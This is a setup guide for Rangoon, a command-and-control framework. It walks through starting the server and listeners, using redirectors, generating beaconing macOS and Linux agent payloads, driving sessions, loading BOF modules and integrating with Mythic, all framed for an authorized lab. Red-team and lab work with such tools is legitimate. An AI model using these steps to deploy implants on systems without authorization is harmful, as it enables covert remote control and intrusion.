# Rangoon first-time setup

This guide is for a first-time user who downloaded Rangoon from GitHub and
wants to run a simple authorized macOS/Linux lab.

Rangoon has three main ways to use it:

| Mode | Use when |
|---|---|
| Desktop UI mode | You want the normal graphical Rangoon operator interface. |
| CLI mode | You want to operate Rangoon from a terminal. |
| Mythic integration mode | You want Rangoon as a Mythic payload type. |

Start with Desktop UI or CLI mode first. Mythic is optional and can be added
later.

## 1. Requirements

Install:

- Go matching the version in `go.mod`
- Git
- Node.js/npm, only if you want the desktop UI
- macOS or Linux lab machine for generated agents

Optional:

- Mythic and Docker, only for Mythic integration
- osxcross, only when a Linux builder must generate full macOS payloads with
  native module support

## 2. Download Rangoon

```sh
git clone https://github.com/mug33nn/Rangoon.git
cd Rangoon
```

Verify the source:

```sh
go mod download
go test ./cmd/... ./internal/...
```

Do not commit runtime files back to GitHub. These are local/generated:

```text
server-state/
out/
downloads/
logs/
.mythic-build/
rangoon-ui/build/
rangoon-ui/frontend/dist/
```

## 3. Start the Rangoon server

For a first local test:

```sh
go run ./cmd/rangoon-server
```

For a normal LAN lab with desktop UI support:

```sh
go run ./cmd/rangoon-server \
  -addr 0.0.0.0:8443 \
  -api-addr 0.0.0.0:9443 \
  -listener-url https://YOUR_SERVER_IP:8443 \
  -operator-password 'change-this-password' \
  -tls-hosts localhost,127.0.0.1,YOUR_SERVER_IP \
  -rotate-tls
```

Replace `YOUR_SERVER_IP` with the IP reachable by your lab agents and operator
UI.

Important:

- `-addr` is where the beacon listener binds.
- `-api-addr` is where the UI/CLI operator API binds.
- `-listener-url` is the URL generated agents connect to.
- `-tls-hosts` must include the IP or DNS name used by the UI/CLI.

## 4. Build and open the desktop UI

```sh
cd rangoon-ui/frontend
npm install
npm run build

cd ..
go build -tags "desktop,production" \
  -ldflags "-s -w -extldflags '-framework UniformTypeIdentifiers'" \
  -o build/bin/rangoon-ui .

./build/bin/rangoon-ui
```

Connect with:

| Field | Example |
|---|---|
| API URL | `https://127.0.0.1:9443` or `https://YOUR_SERVER_IP:9443` |
| CA cert | `../server-state/server.crt` |
| Password | value passed to `-operator-password` |
| Client name | `rangoon-ui` |

If the UI shows a certificate error after changing IPs, restart the server with
the new IP in `-tls-hosts` and use `-rotate-tls`.

## 5. Create a listener

In the server console or CLI client:

```text
rangoon> listener add lab-https --type=https-beacon --bind=0.0.0.0:8443 --url=https://YOUR_SERVER_IP:8443
rangoon> listeners
```

Use `0.0.0.0` only for `--bind`, not for `--url`.

With a redirector:

```text
--bind=0.0.0.0:8443
--url=https://redirector.example:443
```

In that setup, agents connect to the redirector URL, and the redirector forwards
traffic to the Rangoon server/listener.

## 6. Generate an agent

macOS Apple Silicon:

```text
rangoon> generate --listener=lab-https --os=darwin --arch=arm64 --sleep=30 --jitter=20
```

Linux amd64:

```text
rangoon> generate --listener=lab-https --os=linux --arch=amd64 --sleep=30 --jitter=20
```

Linux arm64:

```text
rangoon> generate --listener=lab-https --os=linux --arch=arm64 --sleep=30 --jitter=20
```

Generated payloads are written to `out/`.

Current output formats:

| Target | Format |
|---|---|
| macOS | Mach-O executable |
| Linux | ELF executable |

Run the generated payload on your authorized lab host. A session should appear
in the UI and console.

## 7. Interact with a session

```text
rangoon> sessions
rangoon> interact 1
beacon> help
beacon> info
beacon> whoami
beacon> pwd
beacon> ls
beacon> ps
beacon> env
beacon> sleep 30 20
beacon> back
```

`sleep 30 20` means a 30-second sleep with 20% jitter.

`whoami` shows the current user, UID/GID, groups, and a simple privilege label.

## 8. Use BOF modules

BOF examples and the SDK are in:

```text
bof/
```

Read:

```text
bof/README.md
```

Direct BOF run:

```text
beacon> bof /absolute/path/to/bof/macos/sample.o hello
beacon> bof /absolute/path/to/bof/linux/sample.o hello
```

UI manifest loading:

```text
Modules -> Script Manager -> Load
```

Example manifests:

```text
bof/macos/sample.json
bof/linux/sample.json
bof/macos/ranbelt/ranbelt.json
bof/linux/ranpeas/ranpeas.json
```

Only run BOFs that match the session OS and architecture.

## 9. Use Playbooks

Playbooks are simple local UI automation lists. They queue normal commands for
the selected session.

Open:

```text
Modules -> Playbooks
```

Basic workflow:

1. Select a session.
2. Create a playbook.
3. Add commands and optional arguments.
4. Choose whether to stop or continue on errors.
5. Save and run.

Output appears in the normal Beacon terminal.

## 10. Mythic integration

Mythic support is separate from normal Rangoon mode.

- Normal Rangoon payloads connect to the Rangoon server.
- Mythic Rangoon payloads connect to Mythic using `transport=mythic-http`.

Read:

```text
docs/MYTHIC_USAGE.md
```

Package the payload type:

```sh
./integrations/mythic/package_payload_type.sh
```

Install into Mythic:

```sh
cd /path/to/Mythic
sudo ./mythic-cli install folder /path/to/Rangoon/.mythic-build/rangoon
```

## 11. macOS payloads from Linux

If the Rangoon server or Mythic payload builder runs on Linux and you need full
macOS native support, install osxcross and set:

```sh
export RANGOON_OSXCROSS_ROOT=/path/to/osxcross
```

Read:

```text
docs/DARWIN_CROSS_COMPILE.md
```

Without osxcross, Linux can build only a basic macOS payload if
`RANGOON_ALLOW_DARWIN_NO_CGO=1` is set. That basic mode excludes macOS native
module runners such as BOF/Mach-O/dylib/wasm/rinject support.

## 12. Common first-time issues

### UI certificate error

The API URL IP must be included in `-tls-hosts`.

Restart with:

```sh
go run ./cmd/rangoon-server \
  -api-addr 0.0.0.0:9443 \
  -operator-password 'change-this-password' \
  -tls-hosts localhost,127.0.0.1,YOUR_SERVER_IP \
  -rotate-tls
```

### Agent connection refused

Check:

- listener is running
- payload URL points to a reachable IP/DNS name
- firewall allows the listener port
- `--url` is not `0.0.0.0`

### Check listening ports

macOS:

```sh
lsof -nP -iTCP -sTCP:LISTEN
```

Linux:

```sh
ss -lntp
```

### Mythic payload connects to the wrong port

The Mythic `http` C2 profile controls the callback host, port, and TLS/HTTP
behavior. Make sure the generated payload settings match the C2 profile that is
actually listening.

